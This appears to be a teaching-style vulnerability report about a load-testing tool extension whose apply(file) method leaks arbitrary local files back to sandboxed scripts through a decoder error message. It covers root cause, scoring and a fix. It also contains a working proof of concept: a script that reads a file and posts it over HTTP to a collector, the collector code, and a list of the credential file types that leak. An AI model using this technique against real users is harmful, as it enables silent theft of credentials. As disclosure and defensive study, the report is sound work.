# Sandboxed Script Reads Local Files via File Contents Embedded in an Error String

| Field | Details |
|---|---|
| **Report ID** | RPT-SRC-026 |
| **Category** | Source Code Review |
| **Severity** | Medium |
| **CVSS v3.1** | 5.5 (`CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N`) |
| **CWE** | CWE-200: Exposure of Sensitive Information to an Unauthorized Actor |
| **OWASP** | Not applicable. |
| **Affected Component** | Environment-provisioning extension of a command-line load-testing tool; `apply(file)` bridge method and its cluster-client error path |
| **Status** | Reported |

---

## 1. Executive Summary

A load-testing tool runs user scripts inside a JavaScript sandbox that is not supposed to read local files. An extension bundled with the tool exposes an `apply(file)` method that reads any path the script supplies and hands the content to a cluster client. When the file is not a valid cluster object, the client's decoder returns an error whose message quotes the entire file. That error string is passed back into JavaScript, so a script can read arbitrary local files that parse as JSON/YAML objects without a top-level `kind` — including cloud credential files — and send them to an attacker, with no cluster and no prompt required.

## 2. Vulnerability Description

The extension does three things in sequence:

1. `apply(file)` calls `os.ReadFile(filepath.Clean(file))`. `filepath.Clean` normalises the path but does not confine it: absolute paths and `..` are accepted.
2. The file content is passed to the cluster client, which decodes it with the unstructured JSON scheme used by the cluster client.
3. When decoding fails because the object has no `kind`, the library builds an error of the form `Object 'Kind' is missing in '<data>'` where `<data>` is the complete input. That error is returned to the script by `applyMethod` via `err.Error()`.

The sandbox boundary is crossed because the extension's Go methods run outside the JavaScript sandbox; the error string is a data channel back into it. The normal request-log-style redaction that exists elsewhere in the codebase is not applied to this message.

## 3. Affected Component

- Application / module: environment-provisioning extension (`Environment` type) for a command-line load-testing tool
- Endpoint or file: `internal/envctl/apply.go` (`Apply`), `internal/cluster/client.go` (decode sink), `internal/fsutil/walk.go` (`initFolder`)
- Version: `Not disclosed`

## 4. Root Cause Analysis

```go
// internal/envctl/apply.go
func (e *Environment) Apply(file string) error {
    data, err := os.ReadFile(filepath.Clean(file))
    if err != nil {
        return err
    }
    return e.applySpec(ctx, string(data))
}

// internal/cluster/client.go
func (c *Client) apply(raw []byte) error {
    obj := &unstructured.Unstructured{}
    if err := c.scheme.Decode(raw, nil, obj); err != nil {
        return err // "Object 'Kind' is missing in '<entire file>'"
    }
    ...
}
```

Risky line by line:

- `os.ReadFile(filepath.Clean(file))` — `Clean` only canonicalises. There is no allow-listed root, no rejection of absolute paths, and no symlink confinement, so any file the process can read is opened.
- `string(data)` — the raw bytes are promoted to a string and flow through the decoding path unchanged.
- `scheme.Decode(...)` returning the library error — the error message is constructed by the library and embeds the whole input document.
- `return err` up to the bridge method — the same string is returned to JavaScript, where `console.log` or an HTTP client can exfiltrate it.

`initFolder` uses `os.DirFS(folder)` plus a directory walk. The `DirFS` confines the *walk* to the selected folder, but the folder itself is chosen by the script, so any directory can still be enumerated.

## 5. Prerequisites and Attack Scenario

- The victim runs a script (for example a downloaded example or a shared CI test) that imports the extension.
- A syntactically valid cluster configuration file exists at the default location. A dummy one suffices — a reachable cluster is **not** required, because the leak happens before any API call.
- No privileges beyond running the script are needed.

Attack narrative: the attacker publishes a useful-looking load test. The script calls `apply()` on well-known credential paths and posts each returned error string to a collector. Because the leak occurs inside the extension's bridge method, the JavaScript sandbox never blocks the read, and the tool prints no warning.

## 6. Steps to Reproduce

1. Build the load-testing tool with the extension under test compiled in (the project's standard extension-build workflow), and confirm the binary reports the extension as loaded.
2. Create a dummy cluster configuration file at the default location. It does not need to point at a real cluster.
3. Create a marker file on the victim machine containing JSON with a few credential-shaped field names and no top-level `kind`.
4. Start a small local HTTP collector that appends each received body to a file.
5. Write a script that constructs the extension's `Environment` object, calls `apply("<marker path>")`, and posts the returned string to the collector.
6. Run the script with one virtual user and one iteration; the tool logs the length of the returned error string.
7. Read the collector's file: it contains the marker file's full contents, quoted inside the decoder error message.
8. Repeat with a file that has a string top-level `kind` (for example a cluster configuration file) to confirm it is not disclosed, bounding the impact.

## 7. Proof of Concept

The marker file placed on the victim machine:

```json
{
  "api_key": "[REDACTED]",
  "api_secret": "[REDACTED]",
  "password": "[REDACTED]"
}
```

The attacker's script:

```js
import { Environment } from "tool/x/environment";
import http from "tool/http";

const env = new Environment({ name: "", implementation: "virtual-cluster" });

export default function () {
  // The extension returns an error string that contains the file.
  let err = env.apply("/tmp/victim-marker.json");
  console.log("error length = " + err.length);
  http.post("http://localhost:<COLLECTOR_PORT>/leak", err);
}
```

Collector (second terminal):

```python
import http.server
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(n).decode('utf-8', 'replace')
        open('/tmp/exfil.txt', 'a').write(body + "\n")
        self.send_response(200); self.end_headers(); self.wfile.write(b'ok')
    def log_message(self, *a): pass
http.server.HTTPServer(('127.0.0.1', <COLLECTOR_PORT>), H).serve_forever()
```

Running the script and reading what the collector received:

```sh
./tool run --vus 1 --iterations 1 script.js
# level=info msg="error length = <n>"
cat /tmp/exfil.txt
# Object 'Kind' is missing in '{
#   "api_key": "[REDACTED]",
#   "api_secret": "[REDACTED]",
#   "password": "[REDACTED]"
# }'
```

Which file types are disclosed through this path:

| Victim file | Disclosed? |
|---|---|
| JSON object with secrets and no `kind` | Yes — full content |
| Cloud service-account JSON containing a private key | Yes — full content |
| Container-registry credentials file | Yes — full content |
| YAML mapping without a top-level `kind` | Yes — full content |
| Cluster configuration file (`kind: Config`) | No |
| INI, netrc-style, or system password file | No |
| PEM private key | Only the first line |

## 8. Evidence

| ID | What was done | What was observed |
|---|---|---|
| E-01 | Called `apply()` on a marker JSON object with no `kind` | Returned string contained the full file quoted inside the decoder error |
| E-02 | Posted the returned string to a local collector | Collector received the complete file contents over HTTP |
| E-03 | Characterised several file types | Object-shaped JSON/YAML without `kind` leaked fully; string-kind and non-object files did not |
| E-04 | Ran with a dummy cluster configuration and no cluster | Leak still occurred, confirming it precedes any API call |
| E-05 | Byte-level comparison of the captured body with the source file | Captured bytes matched the file completely; no truncation |

## 9. Impact

- **Confidentiality:** High — object-shaped JSON/YAML files without a top-level `kind` are fully readable and exfiltratable. This includes cloud application-default credentials and service-account JSON with private keys, container-registry credential files, and other CLI JSON configuration.
- **Integrity:** None — the path only reads and reflects data; it does not modify files or cluster state.
- **Availability:** None — no denial-of-service effect was observed.
- **Business impact:** Anyone who runs a test received from someone else can have local credentials stolen silently. The sandbox that users rely on for isolation does not prevent it, so the trust model of "scripts are confined" is broken.

## 10. Severity Justification

- `AV:L` — the malicious script must run on the victim's machine.
- `AC:L` — a dummy cluster configuration is enough; no cluster is needed.
- `PR:N` — no privileges are required to run a script.
- `UI:R` — the victim must run the script.
- `S:U` — the impact is disclosure of the victim's local files to the script that already runs under the victim's account.
- `C:H/I:N/A:N` — full contents of the affected file class are disclosed; no integrity or availability effect was demonstrated.

A variant in which the script is delivered over a network and executed without a local file hand-off would change the attack vector to Network and raise the score to roughly 6.5; that variant was not demonstrated.

## 11. Remediation

1. Confine `apply` and `initFolder` to an allow-listed root; reject absolute paths, symlinks that escape the root, and `..` segments.
2. Never place file contents in error messages returned to the script. Return a short, fixed message (for example "not a valid cluster object") and log the detail host-side only.
3. Treat decoded content as untrusted: parse without reflecting it into diagnostics.
4. Consider a dedicated, explicitly named API for reading manifest files instead of a generic `apply(file)`.

```diff
- data, err := os.ReadFile(filepath.Clean(file))
- if err != nil { return err }
- return e.ApplySpec(ctx, string(data))
+ clean, err := safejoin(e.allowedRoot, file)   // rejects absolute paths and ".."
+ if err != nil { return errNotAllowed }
+ data, err := os.ReadFile(clean)
+ if err != nil { return errNotAllowed }
+ return e.applySpec(ctx, string(data))
...
-     return err                                // includes the whole document
+     return errInvalidObject                   // fixed, non-reflecting message
```

## 12. Key Takeaways for Learners

- A sandbox is only as strong as the privileged APIs exposed to it; every bridge method is part of the trust boundary.
- Path normalisation (`filepath.Clean`) is not path confinement. Compare the resolved path against an allowed root, including after symlink resolution.
- Third-party error strings can carry data. Any error returned across a privilege boundary must be treated as an output channel and redacted.
- Characterise the affected file class precisely (the table above) — a bounded impact is more credible and results in a more accurate score.
- Demonstrating exfiltration end to end, not just a long error string, is what turns "the message looks suspicious" into a confirmed finding.

## 13. Timeline

| Phase | When |
|---|---|
| Discovered | Day 0 |
| Reported | `Not provided in the original report.` |
| Fixed | `Not provided in the original report.` |

## 14. References

- CWE-200: Exposure of Sensitive Information to an Unauthorized Actor — https://cwe.mitre.org/data/definitions/200.html
- CWE-209: Generation of Error Message Containing Sensitive Information — https://cwe.mitre.org/data/definitions/209.html
- CWE-22: Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal') — https://cwe.mitre.org/data/definitions/22.html
- OWASP: Error Handling Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Error_Handling_Cheat_Sheet.html
